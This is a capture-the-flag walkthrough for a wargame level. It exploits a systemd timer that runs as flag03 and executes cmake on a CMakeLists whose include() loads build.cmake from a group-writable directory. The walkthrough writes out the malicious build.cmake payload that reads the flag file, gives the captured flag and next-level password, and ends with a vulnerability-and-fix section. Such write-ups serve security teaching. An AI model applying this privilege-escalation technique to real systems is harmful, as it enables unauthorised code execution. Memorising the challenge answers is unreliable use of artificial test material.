# Level03 → Level04

## Goal
Read `flag03`'s flag, which becomes the password for `level04`.

## 1. Recon
```
whoami && id
# uid=1004(level03) ... groups=...,988(burbclave),...
cat README
# Every Burbclave has rules. Find the loophole.
find / -user flag03 2>/dev/null
# /home/flag03
# /etc/burbclave
# /opt/snowcrash/level03/CMakeLists.txt
```
Two key facts:
- I belong to the **`burbclave`** group (group membership is never random here).
- `/etc/burbclave` is `drwx------ flag03 flag03` (mode 700): being in the
  `burbclave` group does **not** help on that directory. Dead end, by design.

Only one thing is readable right away:
```
ls -l /opt/snowcrash/level03/CMakeLists.txt
# -rw-r----- 1 flag03 level03 2327 ...   <-- group level03 can read it
```

## 2. Read the "rules": CMakeLists.txt
The top 90% of the file is **decoy** (build variables, compiler flags,
versions). The only part that matters is the last block:
```cmake
file(READ "/etc/burbclave/burbclave.conf" CONF_CONTENT)
string(REGEX MATCH "runtime_base=([^\n]+)" _ ${CONF_CONTENT})
set(RUNTIME_BASE ${CMAKE_MATCH_1})
string(REGEX MATCH "workspace=([^\n]+)" _ ${CONF_CONTENT})
set(WORKSPACE_NAME ${CMAKE_MATCH_1})
string(CONCAT RESOLVED_BUILD_PATH "${RUNTIME_BASE}" "/" "${WORKSPACE_NAME}")
include(${RESOLVED_BUILD_PATH}/build.cmake)
```
Read as a story: CMake reads a config, builds a path from it, then
**`include()`s** `<path>/build.cmake`. In CMake, `include()` **executes** the
target file as CMake code. That is the loophole.

## 3. Who runs it, and as whom
```
find / -group burbclave 2>/dev/null
# /var/lib/burbclave
# /var/lib/burbclave/staging
grep -rl 'burbclave' /etc/systemd 2>/dev/null
# /etc/systemd/system/burbclave.timer
# /etc/systemd/system/burbclave.service

cat /etc/systemd/system/burbclave.service
# [Service]
# Type=oneshot
# User=flag03
# ExecStart=/usr/bin/cmake -P /opt/snowcrash/level03/CMakeLists.txt
```
So a systemd **timer runs every minute** and launches `cmake -P` on the
CMakeLists **as flag03**. `-P` means "run this file as a script" → the
`include(.../build.cmake)` executes with flag03's privileges.

The service even shows up as `failed` — because `build.cmake` does not exist
yet, so the `include()` currently fails. Create it and the chain completes.

## 4. The writable drop point
```
ls -ld /var/lib/burbclave /var/lib/burbclave/staging
# drwxrwxr-x 3 root burbclave ... /var/lib/burbclave
# drwxrwxr-x 2 root burbclave ... /var/lib/burbclave/staging
```
`staging` is group-`burbclave`-writable, and I am in that group → I can create
files there. The config resolves to `runtime_base=/var/lib/burbclave` +
`workspace=staging`, so CMake includes `/var/lib/burbclave/staging/build.cmake`
— exactly the directory I can write to.

## 5. Exploit: drop a build.cmake that runs as flag03
```
cat > /var/lib/burbclave/staging/build.cmake <<'EOF'
execute_process(COMMAND sh -c "cat /home/flag03/.flag > /tmp/f3.txt 2>&1; chmod 644 /tmp/f3.txt")
EOF
```
Wait up to one timer tick (<= 60s), then read the result:
```
sleep 65 && cat /tmp/f3.txt
# b209ea91ad7a5c2a0b0f4e195ca4
```
Notes learned along the way:
- `getflag` does not exist on this VM; read `/home/flag03/.flag` directly
  (flag03 can, and the build.cmake runs as flag03).
- A first attempt with `cat /home/flag03/*` missed the flag: the shell glob
  `*` does **not** match dotfiles, and the flag is `.flag`. Target it explicitly.

## 6. Confirm
```
ssh level04@<ip> -p 4242     # password = the flag below
```

## Flag
```
b209ea91ad7a5c2a0b0f4e195ca4
```

## Cleanup
Remove the dropped file so the box is left clean:
```
rm -f /var/lib/burbclave/staging/build.cmake
```

## Vulnerability & fix
A privileged, scheduled job (systemd timer, `User=flag03`) executes a file
(`include(.../build.cmake)`) located in a directory writable by an
unprivileged group (`/var/lib/burbclave/staging`, group `burbclave`). Any
member of that group gains arbitrary code execution as flag03.

Fix:
- Never have a privileged process load/execute code from a directory writable
  by a less-privileged user or group.
- Keep the resolved path fixed and owned/locked by the privileged account
  (0700, owner flag03), and treat config-derived paths as untrusted input.

Lesson: inspect the **system** around the target (groups, systemd units,
timers, writable dirs) before reverse-engineering the binary. The big
CMakeLists is a distraction; the whole exploit is one `include()` line plus a
group-writable directory.
